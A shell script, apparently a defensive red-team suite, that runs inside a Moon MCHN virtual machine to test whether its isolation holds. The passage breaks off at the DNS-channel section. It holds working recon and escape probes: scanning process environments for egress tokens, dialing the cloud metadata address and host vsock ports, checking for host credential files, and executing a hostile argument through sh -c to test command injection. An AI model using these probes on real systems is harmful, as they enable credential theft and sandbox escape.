#!/bin/sh
# Moon MCHN guest-side escape suite.
#
# Runs INSIDE a machine, as the session's user, and probes every boundary Moon
# MCHN promises to hold, plus the escape surfaces a hostile guest would
# enumerate:
#
#   - the host-file boundary: nothing of the host inside unless it was listed;
#   - the network walls: the guest link, the host's own addresses, and the
#     built-in denies such as the cloud metadata address;
#   - the egress policy bypasses docs/SPEC.md already documents: the DNS
#     channel, unnamed flows, and deny-by-hostname against a hostile guest;
#   - the virtual-machine boundary: virtio devices, vsock, the in-guest agent,
#     and anything in the guest that speaks to the host;
#   - secret isolation: the machine's egress token must never be guest-visible.
#
# Usage (the host-side runner, run.sh, does this for you):
#   sh /redteam/redteam.sh <phase> <config PATH> <hostile argument>
#
#   phase = open      — booted with the default policy, allow = ["*"], deny = [];
#   phase = allowlist — allow = ["example.com"];
#   phase = denylist  — allow = ["*"], deny = ["example.com"].
#
# The config PATH is the PATH of the image's config. Root and pid 1 always
# inherit it, and the suite falls back to it when it cannot reach root; the
# runner reads it from the archive, and passes an empty one when it could not.
#
# The hostile argument is the content of the file `hostile-argument` beside
# this suite: text that runs a command wherever a shell parses it. The runner
# passes it so that C08 can tell whether anything between `mchn exec` and this
# suite did.
#
# Each probe is a test, which passes or fails, and prints one line:
#   [ID] VERDICT name — detail
#   PASS — the boundary held, or the machine behaved as SPEC.md says it does;
#   FAIL — a boundary was crossed, a weakness is there, or the probe could not
#          tell: a probe that lacks a tool, or reads an answer it cannot place,
#          fails, so that silence never passes.
# Reconnaissance prints the same line with INFO where the verdict goes: data
# for the reader, which is no test and counts for nothing in the result.
#
# Three probes pin a limit that SPEC.md documents (Known limitations): E01, F01
# and H03 pass while the limit stands, and fail the day it closes, when the
# SPEC and the probe change together.
#
# Exit status: 0 when every probe passed, 1 when one failed, 2 for a suite that
# cannot run: a phase it does not know, or an image that lacks a command it
# calls.
#
# The suite writes nothing outside /tmp, never changes the machine's
# configuration, and sends no data to any third party beyond the DNS and TCP
# traffic an ordinary guest makes: the exfiltration demo carries its payload
# to a name under `.invalid`, the TLD reserved to never resolve, so only the
# resolver chain ever sees the bytes.
#
# POSIX sh only: the official image's `sh` is bash. The suite runs on the
# guest contract (sh, printf, tee, kill), the image's GNU coreutils, and ten
# commands the redteam image adds as BusyBox applets: awk, dmesg, find, grep,
# ip, nc, netstat, nslookup, sed and wget. The deeper probes (TLS with a chosen
# SNI, vsock) call openssl and socat, which the redteam image carries too.

SUITE="redteam"
PHASE="${1:-open}"
CONFIG_PATH="${2:-}"
HOSTILE="${3:-}"
REPORT_DIR="/tmp/redteam"

# The hostile argument as the runner sent it: the mount brings the file here
# without `mchn exec`. RAN starts the name of the file each of its commands
# leaves when it runs.
HOSTILE_FILE="/redteam/hostile-argument"
RAN="/tmp/redteam-ran"

# Every command the suite calls. A missing one would read as an empty answer,
# which a probe takes for a held wall, so the suite looks for each before its
# first probe. getcap, sudo and doas stay out: their absence is an answer.
TOOLS="awk cat date dmesg find fold grep head id ip ls mkdir nc netstat nslookup
od openssl paste readlink rm script sed sleep socat sort stat tail timeout touch
tr uname unshare wc wget"

# The probes that passed and failed, and the ids of the failed ones.
PASS=0
FAIL=0
FAILED=""

# ---------------------------------------------------------------------------
# Reporting
# ---------------------------------------------------------------------------

# report VERDICT ID NAME DETAIL: prints a probe's line and counts its verdict.
# INFO is reconnaissance, which no count holds.
report() {
    case "$1" in
        PASS) PASS=$((PASS + 1)) ;;
        FAIL)
            FAIL=$((FAIL + 1))
            FAILED="$FAILED $2"
            ;;
    esac
    printf '[%s] %-4s %s — %s\n' "$2" "$1" "$3" "$4"
}

# cannot_tell ID NAME WHY: fails a probe that could not reach a verdict, for
# want of a tool or of an answer it can place.
cannot_tell() {
    report FAIL "$1" "$2" "cannot tell: $3"
}

# report_no_count: a line that belongs to an already-counted probe.
report_extra() {
    printf '        %s\n' "$1"
}

# ---------------------------------------------------------------------------
# Small helpers
# ---------------------------------------------------------------------------

# has TOOL: whether a command exists on PATH.
has() {
    command -v "$1" >/dev/null 2>&1
}

# hex STRING: the string's bytes as lowercase hex.
hex() {
    printf '%s' "$1" | od -An -tx1 | tr -d ' \n'
}

# tcp_probe ADDR PORT TIMEOUT: connects, sends a plain `GET / HTTP/1.0`
# request, and reads whatever comes back. Some servers drop a request whose
# sender closes its side right after it, so a sleep left in the background
# holds the probe's side open; the probe still returns as soon as nc does.
# Prints:
#   REACHED (<first bytes>) — a service answered with data;
#   UNSENT (<nc's message>) — the dial never left the guest: its kernel ended
#                             it for want of a route, of a source address or
#                             of an interface, or the name did not resolve;
#   RESET/DENIED            — no data, and the flow was cut or timed out;
#   TOOL-MISSING (nc)       — the probe could not run.
# The decider answers the guest's TCP handshake before it judges the flow, so
# only data back is sound proof that anything answered. `nc -v` names the error
# that ends a dial, a refusal excepted, which it reports with silence.
tcp_probe() {
    addr="$1"
    port="$2"
    timeout="$3"
    has nc || { printf 'TOOL-MISSING (nc)'; return; }
    out="$( { printf 'GET / HTTP/1.0\r\n\r\n'; sleep "$timeout" 2>/dev/null & } | timeout "$timeout" nc -v -w "$timeout" "$addr" "$port" 2>"$REPORT_DIR/nc.err" | head -c 48 | tr '\000-\010\013\014\016-\037' '?')"
    unsent="$(grep -E 'Invalid argument|Cannot assign requested address|Network is unreachable|bad address' "$REPORT_DIR/nc.err" 2>/dev/null | head -n 1)"
    if [ -n "$out" ]; then
        printf 'REACHED (%s)' "$out"
    elif [ -n "$unsent" ]; then
        printf 'UNSENT (%s)' "$unsent"
    else
        printf 'RESET/DENIED'
    fi
}

# tls_probe HOST PORT SNI: connects with openssl s_client, sends a TLS hello
# carrying SNI, and reads the reply. The decider answers a denied flow's TCP
# handshake before it judges it, so "CONNECTED" alone proves nothing; and
# OpenSSL 3.5 prints "Verify return code: 0 (ok)" even for a handshake that
# read zero bytes, so that line proves nothing either (it read as one in
# every run before 2026-11-28, and a reset flow as a completed handshake).
# Only the peer's own answer proves the flow passed the lists: a certificate
# received, or any bytes at all. Prints COMPLETED (a certificate arrived),
# ANSWERED (the peer spoke, certificate or not — for a denied flow that is a
# crossing), CUT (the flow was reset with nothing read), or AMBIGUOUS, each
# with the byte counts as the evidence.
tls_probe() {
    host=$1
    port=$2
    sni=$3
    out="$(timeout 15 openssl s_client -connect "$host:$port" -servername "$sni" </dev/null 2>&1)"
    read_bytes="$(printf '%s\n' "$out" | sed -n 's/.*SSL handshake has read \([0-9]\{1,\}\) bytes.*/\1/p' | head -n 1)"
    evidence="$(printf '%s\n' "$out" | grep "SSL handshake has read" | head -n 1)"
    [ -n "$evidence" ] || evidence="$(printf '%s\n' "$out" | tail -n 1)"
    case "$out" in
        *"Certificate chain"*)
            printf 'COMPLETED (%s)' "$evidence"
            ;;
        *"no peer certificate"*)
            if [ "${read_bytes:-0}" -gt 0 ]; then
                printf 'ANSWERED (%s)' "$evidence"
            else
                printf 'CUT (%s)' "$evidence"
            fi
            ;;
        *reset* | *Reset* | *errno* | *refused* | *unreachable* | *"handshake failure"*)
            printf 'CUT (%s)' "$evidence"
            ;;
        *)
            printf 'AMBIGUOUS (%s)' "$evidence"
            ;;
    esac
}

# host_artifact PATH ID: FAIL if a host-flavored path exists in the guest.
host_artifact() {
    path="$1"
    id="$2"
    if [ -e "$path" ]; then
        report FAIL "$id" "host artifact at $path" \
            "present inside the guest: a fresh machine shares nothing"
    else
        report PASS "$id" "host artifact at $path" \
            "absent, as a fresh machine promises"
    fi
}

# owner_of PATH: the uid of a path's owner, a link followed to its target. It
# fails when the owner cannot be read: an answer that is no number is none.
owner_of() {
    path_owner="$(stat -L -c %u "$1" 2>/dev/null)" || return 1
    case "$path_owner" in
        '' | *[!0-9]*) return 1 ;;
    esac
    printf '%s' "$path_owner"
}

# held_or_unread UID: reads the files a process is made of, one a line, and
# prints, for each file and every directory above it up to /, `held PATH` when
# the user UID owns the path or can write it, and `unread PATH` when its owner
# could not be read. A relative path names no way up to /: it stands alone,
# and reads as unread.
held_or_unread() {
    while IFS= read -r path; do
        while :; do
            printf '%s\n' "$path"
            case "$path" in
                / | [!/]*) break ;;
            esac
            path="${path%/*}"
            [ -n "$path" ] || path=/
        done
    done | sort -u | while IFS= read -r path; do
        if [ "${path#/}" = "$path" ] || ! path_owner="$(owner_of "$path")"; then
            printf 'unread %s\n' "$path"
        elif [ "$path_owner" = "$1" ] || [ -w "$path" ]; then
            printf 'held %s\n' "$path"
        fi
    done
}

# holder DIR: who can put a file in a directory. `user` when the directory is
# the session user's own or writable, or does not exist yet and the nearest
# one above it that does is. `unread PATH` when the owner of that directory,
# PATH, could not be read. `system` otherwise.
holder() {
    place="$1"
    while [ ! -e "$place" ]; do
        case "$place" in
            */*) place="${place%/*}" ;;
            *) place=. ;;
        esac
        [ -n "$place" ] || place=/
    done
    if [ -w "$place" ]; then
        printf 'user'
    elif ! place_owner="$(owner_of "$place")"; then
        printf 'unread %s' "$place"
    elif [ "$place_owner" = "$(id -u)" ]; then
        printf 'user'
    else
        printf 'system'
    fi
}

# user_holds DIR: whether the session user holds a directory. One whose owner
# cannot be read counts as held: nothing shows it to be the system's.
user_holds() {
    [ "$(holder "$1")" != system ]
}

# held_in PATH: the directories of a PATH that the session user holds, in
# order, space-separated. An empty entry is the current directory. The split
# uses parameter expansion, which neither field-splits nor globs an entry.
held_in() {
    held_dirs=""
    path_rest="$1:"
    while [ -n "$path_rest" ]; do
        path_dir="${path_rest%%:*}"
        path_rest="${path_rest#*:}"
        [ -n "$path_dir" ] || path_dir=.
        ! user_holds "$path_dir" || held_dirs="$held_dirs $path_dir"
    done
    printf '%s' "${held_dirs# }"
}

# trail PATH: follows an absolute path the way the kernel does, one part at a
# time, and prints the directory that holds each link on the way, one a line:
# whoever holds that directory replaces the link, and so what the path ends
# at. The end itself, free of links, stays in `trail_end`. A walk that meets
# more links than the kernel follows, 40, ends at the link it stopped on.
trail() {
    trail_end=""
    trail_rest="${1#/}"
    trail_links=0
    while [ -n "$trail_rest" ]; do
        case "$trail_rest" in
            */*)
                trail_part="${trail_rest%%/*}"
                trail_rest="${trail_rest#*/}"
                ;;
            *)
                trail_part="$trail_rest"
                trail_rest=""
                ;;
        esac
        case "$trail_part" in
            '' | .) continue ;;
            ..)
                trail_end="${trail_end%/*}"
                continue
                ;;
        esac
        if [ ! -L "$trail_end/$trail_part" ]; then
            trail_end="$trail_end/$trail_part"
            continue
        fi
        printf '%s\n' "${trail_end:-/}"
        trail_links=$((trail_links + 1))
        trail_target="$(readlink "$trail_end/$trail_part" 2>/dev/null)"
        if [ -z "$trail_target" ] || [ "$trail_links" -gt 40 ]; then
            trail_end="$trail_end/$trail_part"
            return
        fi
        case "$trail_target" in
            /*) trail_end="" ;;
        esac
        trail_rest="$trail_target/$trail_rest"
    done
    [ -n "$trail_end" ] || trail_end=/
}

# system_programs PATH: what decides which file each name runs in the system
# directories of a PATH, one path a line. A system directory is one the
# session user does not hold: a name it has resolves to the system's file
# whoever asks. For each, that is the directory itself, the file every name
# in it ends at, and the directory of every link on the way there. A relative
# directory is read from where the suite stands, as I05 reads it.
#
# What cannot be read is said, where a line left out would pass in silence:
#   - a link that leads nowhere gives where it points, which has no owner;
#   - a directory whose names cannot be listed, or that lies under one the
#     session user cannot enter, gives `unlisted DIR`. One that is not there,
#     under a directory that can be searched, holds no name and gives nothing;
#   - a directory whose owner could not be read, which I05 counts as held, is
#     given as it is, for the caller to find that owner unread.
system_programs() {
    oldIFS="$IFS"
    IFS=:
    for system_dir in $1; do
        case "$system_dir" in
            /*) ;;
            *) system_dir="$(pwd -P)/$system_dir" ;;
        esac
        system_holder="$(holder "$system_dir")"
        case "$system_holder" in
            user) continue ;;
            unread\ *)
                printf '%s\n' "${system_holder#unread }"
                continue
                ;;
        esac
        trail "$system_dir"
        system_dir="$trail_end"
        if [ ! -d "$system_dir" ]; then
            system_above="$system_dir"
            while [ ! -e "$system_above" ]; do
                system_above="${system_above%/*}"
                [ -n "$system_above" ] || system_above=/
            done
            [ "$system_above" = "$system_dir" ] || [ ! -d "$system_above" ] || [ -x "$system_above" ] ||
                printf 'unlisted %s\n' "$system_dir"
            continue
        fi
        if [ ! -r "$system_dir" ] || [ ! -x "$system_dir" ]; then
            printf 'unlisted %s\n' "$system_dir"
            continue
        fi
        printf '%s\n' "$system_dir"
        for program in "$system_dir"/* "$system_dir"/.[!.]* "$system_dir"/..?*; do
            [ -e "$program" ] || [ -L "$program" ] || continue
            trail "$program"
            printf '%s\n' "$trail_end"
        done
    done
    IFS="$oldIFS"
}

# mount_table: the guest's mount table.
mount_table() {
    cat /proc/mounts 2>/dev/null
}

# env_of PID: the environment of a process, if this user may read it.
env_of() {
    [ -r "/proc/$1/environ" ] || return 0
    tr '\000' '\n' <"/proc/$1/environ" 2>/dev/null
}

# cmd_of PID: the command line of a process on one line, if this user may read
# it. An argument may hold a newline, as this suite's own hostile one does.
cmd_of() {
    [ -r "/proc/$1/cmdline" ] || return 0
    tr '\000\n' '  ' <"/proc/$1/cmdline" 2>/dev/null
}

# shell_greeting TERMINFO [unshare -r]: what an interactive /bin/sh writes to a
# pseudo-terminal before its first prompt, with TERM naming a terminal only the
# TERMINFO directory describes. `unshare -r` runs the shell as root of a user
# namespace of its own, whose uid 0 is the uid ncurses checks before it reads
# TERMINFO, TERMINFO_DIRS and ~/.terminfo. The shell reads `exit` and ends.
shell_greeting() {
    printf 'exit\n' | TERM=moonmchn-planted TERMINFO="$1" timeout 10 \
        script -q -c "${2:-} /bin/sh --norc --noprofile -i" /dev/null 2>/dev/null
}

# found_terminal OUTPUT: whether a shell's line editing found a description of
# its terminal. Readline turns on bracketed paste, ESC [?2004h, on a terminal it
# has a description for, and on none it lacks one for.
found_terminal() {
    case "$1" in
        *"$(printf '\033')[?2004h"*) return 0 ;;
        *) return 1 ;;
    esac
}

# ---------------------------------------------------------------------------
# [A] Reconnaissance
# ---------------------------------------------------------------------------

section_recon() {
    printf '\n== [A] Reconnaissance (informational) ==\n'

    report INFO A01 "identity" "$(id 2>/dev/null)"
    report_extra "kernel: $(uname -r 2>/dev/null)"
    report_extra "PATH=$PATH"

    # Everything the guest can learn about the engine that runs it is attack
    # surface for a guest hunting a VMM it knows exploits for.
    for f in /sys/class/dmi/id/product_name /sys/class/dmi/id/sys_vendor; do
        [ -r "$f" ] && report_extra "$f: $(cat "$f")"
    done
    # shellcheck disable=SC2012  # sysfs device names hold no spaces or newlines; ls is the natural listing
    report_extra "virtio devices: $(ls /sys/bus/virtio/devices 2>/dev/null | tr '\n' ' ')"
    # shellcheck disable=SC2012  # sysfs device names hold no spaces or newlines; ls is the natural listing
    report_extra "pci devices: $(ls /sys/bus/pci/devices 2>/dev/null | tr '\n' ' ')"
    report_extra "resolver: $(grep -v '^#' /etc/resolv.conf 2>/dev/null | tr '\n' ' ')"

    if dmesg >/dev/null 2>&1; then
        hints="$(dmesg 2>/dev/null | grep -ciE 'smolvm|kvm|krun|crosvm|firecracker|virtio' || true)"
        report INFO A02 "kernel log" \
            "readable without root, $hints VMM/device mention(s): the guest studies its VMM for free"
    else
        report INFO A02 "kernel log" "not readable as this user (good)"
    fi
}

# ---------------------------------------------------------------------------
# [B] The host-file boundary
# ---------------------------------------------------------------------------

section_mounts() {
    printf '\n== [B] Host-file boundary ==\n'

    # The mount table is the truth about what is shared. A guest that finds a
    # host path here that nobody listed has already crossed the file boundary.
    # run.sh lists one mount, /redteam. A table that does not show it, because
    # it could not be read or because the suite ran without run.sh, would not
    # show another shared filesystem either: the probe cannot tell.
    table="$(mount_table)"
    printf '%s\n' "$table" |
        grep -vE ' (proc|sysfs|devpts|tmpfs|cgroup|cgroup2|mqueue|devtmpfs|bpf|tracefs|debugfs|configfs|fusectl|pstore) ' |
        grep -vE ' / (overlay|squashfs) ' |
        while IFS= read -r line; do
            [ -n "$line" ] && report_extra "$line"
        done

    shared="$(printf '%s\n' "$table" | awk '$3 ~ /^(9p|virtiofs|nfs[0-9]*|fuse(blk|\..+)?)$/ { print $2 }' | sort -u)"
    unlisted="$(printf '%s\n' "$shared" | grep -vx '/redteam' | tr '\n' ' ')"
    if ! printf '%s\n' "$shared" | grep -qx '/redteam'; then
        cannot_tell B01 "unlisted shared filesystem" \
            "the mount table does not show /redteam, the one mount run.sh lists: it could not be read, or the suite ran without run.sh"
    elif [ -n "$unlisted" ]; then
        report FAIL B01 "unlisted shared filesystem" \
            "a host-shared filesystem (9p/virtiofs/fuse/nfs) is mounted that no mount lists: $unlisted"
    else
        report PASS B01 "unlisted shared filesystem" \
            "no shared filesystem beyond /redteam, the one mount run.sh lists"
    fi

    # run.sh mounts this suite at /redteam, read-only. A write that succeeds
    # would mean a mounted host directory ignores its read_only flag.
    if [ -d /redteam ]; then
        if touch /redteam/.escape-ro-probe >/dev/null 2>&1; then
            rm -f /redteam/.escape-ro-probe
            report FAIL B02 "read-only mount honored" \
                "/redteam accepted a write although it was mounted read_only"
        else
            report PASS B02 "read-only mount honored" "the write was refused"
        fi
        # shellcheck disable=SC2012  # the guest's own top-level directory names; ls is fine
        report INFO B03 "mount traversal" \
            ".. from /redteam resolves to the guest's own tree: $(ls /redteam/../ 2>/dev/null | tr '\n' ' ')"
    else
        cannot_tell B02 "read-only mount honored" \
            "no /redteam mount: run through run.sh, or list a mount yourself"
    fi

    # Host artifacts that have no business inside a fresh machine.
    host_artifact /home/moonmchn/.ssh B04
    host_artifact /home/moonmchn/.aws B05
    host_artifact /home/moonmchn/.kube B06
    host_artifact /home/moonmchn/.docker B07
    host_artifact /home/moonmchn/.gitconfig B08
    host_artifact /home/moonmchn/.config/gh B09
    host_artifact /home/moonmchn/.netrc B10
    host_artifact /var/run/docker.sock B11
    host_artifact /Users B12
}

# ---------------------------------------------------------------------------
# [C] Agent, channels, and secret isolation
# ---------------------------------------------------------------------------

section_agent_and_secrets() {
    printf '\n== [C] Agent, channels, and secret isolation ==\n'

    # Every process but the sessions belongs to the engine's agent or its
    # helpers: the guest's one way to speak to the host. The suite reports
    # everything about them a guest can see, capped to keep the report short.
    count=0
    agent_like=0
    for dir in /proc/[0-9]*; do
        [ -d "$dir" ] || continue
        pid="${dir#/proc/}"
        cmd="$(cmd_of "$pid")"
        [ -z "$cmd" ] && continue
        count=$((count + 1))
        [ "$count" -le 25 ] && report_extra "pid $pid: $cmd"
        case "$cmd" in
            *agent* | *smolvm* | *krun* | *init* | *supervis*) agent_like=$((agent_like + 1)) ;;
        esac
    done
    report INFO C01 "process table" \
        "$count processes, $agent_like agent-like: each is in-guest attack surface"

    # Listeners inside the guest: the agent often serves its channel on a
    # local socket, and a listener is where a hostile process could speak
    # the agent's protocol back at the host.
    if has netstat; then
        netstat -tln 2>/dev/null | grep -iE 'listen|proto' | head -n 40 | while IFS= read -r line; do
            report_extra "$line"
        done
    fi
    for f in /proc/net/tcp /proc/net/tcp6 /proc/net/unix; do
        [ -r "$f" ] && head -n 25 "$f" | sed 's/^/        /'
    done
    report INFO C02 "listeners" "see the tables above: every listener is in-guest attack surface"

    # The egress token authenticates this machine's flows at the daemon's
    # decider. It is minted on the host, handed to the engine's environment,
    # and must never be readable inside the guest: a guest holding it could
    # frame its own flows as the machine's.
    token_vars=0
    for dir in /proc/[0-9]*; do
        [ -d "$dir" ] || continue
        pid="${dir#/proc/}"
        hits="$(env_of "$pid" | grep -cE 'INTERCEPTOR|_TOKEN|SMOLVM_' || true)"
        if [ "$hits" -gt 0 ]; then
            env_of "$pid" | grep -E 'INTERCEPTOR|_TOKEN|SMOLVM_' | while IFS= read -r line; do
                report_extra "pid $pid: $line"
            done
            token_vars=$((token_vars + hits))
        fi
    done
    if [ "$token_vars" -gt 0 ]; then
        report FAIL C03 "egress token isolation" \
            "$token_vars token/VMM variable(s) readable in guest process environments"
    else
        report PASS C03 "egress token isolation" \
            "no token, interceptor, or VMM variable in any readable environment"
    fi

    # A 64-hex blob long enough to be a token, in the session's own env. Every
    # session has an environment: one that reads as empty was not read.
    session_env="$(env_of $$)"
    blob="$(printf '%s\n' "$session_env" | grep -oE '[0-9a-f]{64}' | head -n 1 || true)"
    if [ -z "$session_env" ]; then
        cannot_tell C04 "session environment" \
            "the session's own environment, /proc/$$/environ, could not be read"
    elif [ -n "$blob" ]; then
        report FAIL C04 "session environment" "64-hex secret candidate: $blob"
    else
        report PASS C04 "session environment" "no 64-hex token candidate in the session's environment"
    fi

    # vsock: the classic guest-to-host channel. If the VMM exposes it, every
    # host-side vsock listener is direct escape surface. Only opening a socket
    # tells whether it does: the engine's kernel builds vsock in, so
    # /proc/modules never lists it, and a session's /dev holds no /dev/vsock,
    # while socket(AF_VSOCK) works for any user. (Until 2026-12-04 this probe
    # read those two files, and PASSed on every run.) The dial stays inside the
    # guest, CID 1, on the engine agent's port.
    #
    # socat says how a dial ended, and three ends are an answer. `E socket(`
    # with "Address family not supported by protocol" is the family missing. A
    # dial that connects, or that fails at `connect(`, opened its socket: the
    # family is there. Any other end, such as a socat built without vsock or one
    # left without a file descriptor, tells nothing. (Until 2026-12-17 every
    # `E socket(` read as a missing family, and every other end as a socket.)
    #
    # The guest's kernel gives a vsock connect two seconds, well inside the ten
    # `timeout` allows, so socat itself reports how each dial ended.
    if has socat; then
        dial="$(timeout 10 socat -u /dev/null VSOCK-CONNECT:1:6000 2>&1)"
        dial_rc=$?
        case "$dial_rc $dial" in
            *"E socket("*"Address family not supported by protocol"*) vsock=absent ;;
            "0 "* | *"E connect("*) vsock=present ;;
            *) vsock=unclear ;;
        esac
        case "$vsock" in
            absent)
                report INFO C05 "vsock exposure" \
                    "AF_VSOCK is not available to the guest: $(printf '%s\n' "$dial" | tail -n 1)"
                report PASS C06 "host vsock services" \
                    "no guest process can dial the host: AF_VSOCK is not available"
            ;;
            unclear)
                cannot_tell C06 "host vsock services" \
                    "socat's dial ended without telling whether AF_VSOCK is available (exit status $dial_rc): $(printf '%s\n' "$dial" | tail -n 1)"
            ;;
            present)
                report INFO C05 "vsock exposure" \
                    "AF_VSOCK is available to the guest, which opened a vsock socket as this user: C06 looks for host-side listeners"
                # A dial to the host that connects, or that brings bytes back,
                # found a listener. One the host refuses or resets, or that the
                # kernel gives up on, found none: this engine's host side leaves
                # a port nobody serves unanswered. Any other end found neither.
                answered=""
                unclear=""
                for port in 1024 1234 5555 7777 49152; do
                    out="$(timeout 10 socat - "VSOCK-CONNECT:2:$port" </dev/null 2>"$REPORT_DIR/vsock.err")"
                    rc=$?
                    said="$(tail -n 1 "$REPORT_DIR/vsock.err" 2>/dev/null)"
                    if [ -n "$out" ] || [ "$rc" -eq 0 ]; then
                        answered="$answered $port"
                    else
                        case "$said" in
                            *"E connect("*"Connection timed out" | *"E connect("*"Connection reset by peer" | *"E connect("*"Connection refused") ;;
                            *) unclear="$unclear $port (exit status $rc: ${said:-no message})" ;;
                        esac
                    fi
                done
                if [ -n "$answered" ]; then
                    report FAIL C06 "host vsock services" \
                        "host CID 2 answered on vsock port(s)$answered: a host-side listener in every guest process's reach"
                elif [ -n "$unclear" ]; then
                    cannot_tell C06 "host vsock services" \
                        "a dial to host CID 2 ended without telling whether a listener is there, on port$unclear"
                else
                    report PASS C06 "host vsock services" \
                        "no probed port on host CID 2 answered (1024 1234 5555 7777 49152)"
                fi
            ;;
        esac
    else
        cannot_tell C06 "host vsock services" \
            "socat not installed; the redteam image (make redteam) carries it"
    fi

    # C08: a session's command is argv end to end (SPEC.md, Sessions): nothing
    # between `mchn exec` and the program it starts takes an argument for shell
    # code. run.sh starts this suite with a hostile third argument, the content
    # of /redteam/hostile-argument, which the mount brings here without
    # `mchn exec`. A shell that parses the argument runs `touch`, wherever the
    # argument stands in its script. Bare: at the command substitution, the
    # backticks, the semicolon and the newline. In double quotes: past the
    # double quote that ends them, and at the substitution and the backticks. In
    # single quotes: past the single quote that ends them. Each `touch` leaves a
    # file named after its part of the argument.
    #
    # A file is a command that ran. The lack of one proves nothing alone, so
    # the probe then parses the argument itself, in each of the three places,
    # and expects every part's file: the control that this guest's shell, its
    # /tmp and its `touch` would have shown a shell on the way.
    ran=""
    for file in "$RAN"-*; do
        [ -e "$file" ] && ran="$ran ${file#"$RAN"-}"
    done
    rm -f "$RAN"-* 2>/dev/null
    sent="$(cat "$HOSTILE_FILE" 2>/dev/null)"
    if [ -n "$ran" ]; then
        report FAIL C08 "command injection through a session argument" \
            "a shell on the way to the session parsed the hostile argument and ran its commands:$ran"
    elif [ -z "$sent" ] || [ -z "$HOSTILE" ]; then
        cannot_tell C08 "command injection through a session argument" \
            "no hostile argument arrived, or $HOSTILE_FILE could not be read: run through run.sh"
    elif [ "$HOSTILE" != "$sent" ]; then
        report FAIL C08 "command injection through a session argument" \
            "the hostile argument arrived changed, as hex $(hex "$HOSTILE")"
    else
        sh -c ": $sent" </dev/null >/dev/null 2>&1
        sh -c ": \"$sent\"" </dev/null >/dev/null 2>&1
        sh -c ": '$sent'" </dev/null >/dev/null 2>&1
        silent=""
        for part in single double substitution backtick semicolon newline; do
            [ -e "$RAN-$part" ] || silent="$silent $part"
        done
        rm -f "$RAN"-* 2>/dev/null
        if [ -n "$silent" ]; then
            cannot_tell C08 "command injection through a session argument" \
                "a shell that parses the hostile argument here leaves no file for:$silent, so the lack of one proves nothing"
        else
            report PASS C08 "command injection through a session argument" \
                "the hostile argument arrived byte for byte and ran no command; a shell that parses it here runs all six"
        fi
    fi
}

# ---------------------------------------------------------------------------
# [D] Network walls
# ---------------------------------------------------------------------------

section_network_walls() {
    printf '\n== [D] Network walls: guest link, host, metadata ==\n'

    # An IPv4 dial has a route in every guest, so one that never left it proves
    # nothing: the probe cannot tell. An IPv6 dial leaves only where the engine
    # gave the guest IPv6, which it does on a host with working IPv6. Without it
    # nothing can answer, and the decider's IPv6 rules stay unexercised: D02 and
    # D04 pass, and say which of the two they saw, from how the dial ended.
    unexercised="nothing answered, and the decider's IPv6 rule was not exercised"

    # The cloud metadata address is a built-in deny under every policy: reaching
    # it would hand the guest the host's cloud credentials.
    m1="$(tcp_probe 169.254.169.254 80 4)"
    case "$m1" in
        REACHED*) report FAIL D01 "cloud metadata (v4)" "169.254.169.254:80 answered: $m1" ;;
        TOOL-MISSING*) cannot_tell D01 "cloud metadata (v4)" "$m1" ;;
        UNSENT*) cannot_tell D01 "cloud metadata (v4)" "the dial never left the guest: $m1" ;;
        *) report PASS D01 "cloud metadata (v4)" "denied ($m1), as the built-in deny promises" ;;
    esac

    # The same address in its link-local IPv6 form. The guest's kernel ends a
    # dial to a link-local address that names no interface before a packet
    # leaves, so the probe names the guest link's own, the default route's.
    # (Until 2026-12-17 it named none, and read the kernel's refusal as a
    # denial.) Such an address is reached through a neighbour on that link, or
    # not at all: where no neighbour answers for it, no flow reached the gateway.
    link="$(ip route show default 2>/dev/null | awk '{ for (i = 1; i < NF; i++) if ($i == "dev") { print $(i + 1); exit } }')"
    if [ -z "$link" ]; then
        cannot_tell D02 "cloud metadata (v6)" \
            "the guest has no default route, which names the guest link's interface"
    else
        m2="$(tcp_probe "fe80::a9fe:a9fe%$link" 80 4)"
        neighbour="$(ip -6 neigh show fe80::a9fe:a9fe dev "$link" 2>/dev/null)"
        case "$m2" in
            REACHED*) report FAIL D02 "cloud metadata (v6)" "fe80::a9fe:a9fe:80 answered: $m2" ;;
            TOOL-MISSING*) cannot_tell D02 "cloud metadata (v6)" "$m2" ;;
            UNSENT*)
                report PASS D02 "cloud metadata (v6)" "$unexercised: the dial never left the guest ($m2)"
            ;;
            *)
                case "$neighbour" in
                    *REACHABLE* | *STALE* | *DELAY* | *PROBE*)
                        report PASS D02 "cloud metadata (v6)" "denied ($m2), as the built-in deny promises"
                    ;;
                    *)
                        report PASS D02 "cloud metadata (v6)" \
                            "$unexercised: no neighbour on $link answers for the address, so no flow reached the gateway ($m2)"
                    ;;
                esac
            ;;
        esac
    fi

    # The guest link: 100.96.0.1 and fd53:4d00::1 run the engine's gateway on
    # the host. The decider denies them under every policy, so nothing there
    # may answer, whatever the egress lists say.
    gateway_fail=0
    for port in 22 53 80 443 2375 3000 5432 6379 8080 9090; do
        g="$(tcp_probe 100.96.0.1 "$port" 3)"
        case "$g" in
            REACHED*)
                report FAIL D03 "guest link 100.96.0.1:$port" \
                    "the host-side gateway answered: $g — a host service in guest reach"
                gateway_fail=1
            ;;
            TOOL-MISSING*)
                cannot_tell D03 "guest link 100.96.0.1" "$g"
                gateway_fail=1
            ;;
            UNSENT*)
                cannot_tell D03 "guest link 100.96.0.1" "the dial to port $port never left the guest: $g"
                gateway_fail=1
            ;;
        esac
    done
    [ "$gateway_fail" -eq 0 ] && report PASS D03 "guest link 100.96.0.1" \
        "no probed port on the gateway answered"
    g6="$(tcp_probe fd53:4d00::1 80 3)"
    case "$g6" in
        REACHED*) report FAIL D04 "guest link (v6)" "fd53:4d00::1:80 answered: $g6" ;;
        TOOL-MISSING*) cannot_tell D04 "guest link (v6)" "$g6" ;;
        UNSENT*) report PASS D04 "guest link (v6)" "$unexercised: the dial never left the guest ($g6)" ;;
        *) report PASS D04 "guest link (v6)" "denied ($g6)" ;;
    esac

    # Loopback, from the guest, is the guest's own stack: the probe proves only
    # what the guest itself runs; the loopback wall lives in the gateway.
    l="$(tcp_probe 127.0.0.1 22 2)"
    case "$l" in
        REACHED*) report INFO D05 "guest loopback" "the guest itself listens on 127.0.0.1:22 ($l)" ;;
        *) report INFO D05 "guest loopback" "nothing on the guest's 127.0.0.1:22 ($l)" ;;
    esac
}

# ---------------------------------------------------------------------------
# [E] The DNS channel
# ---------------------------------------------------------------------------

section_dns_channel() {
    printf '\n== [E] The DNS channel (documented limit) ==\n'

    # DNS resolves freely, whatever the egress lists say (SPEC.md, Known
    # limitations): a guest hands data to whoever runs a domain's nameservers
    # through the names it queries, and gets data back in the answers. The
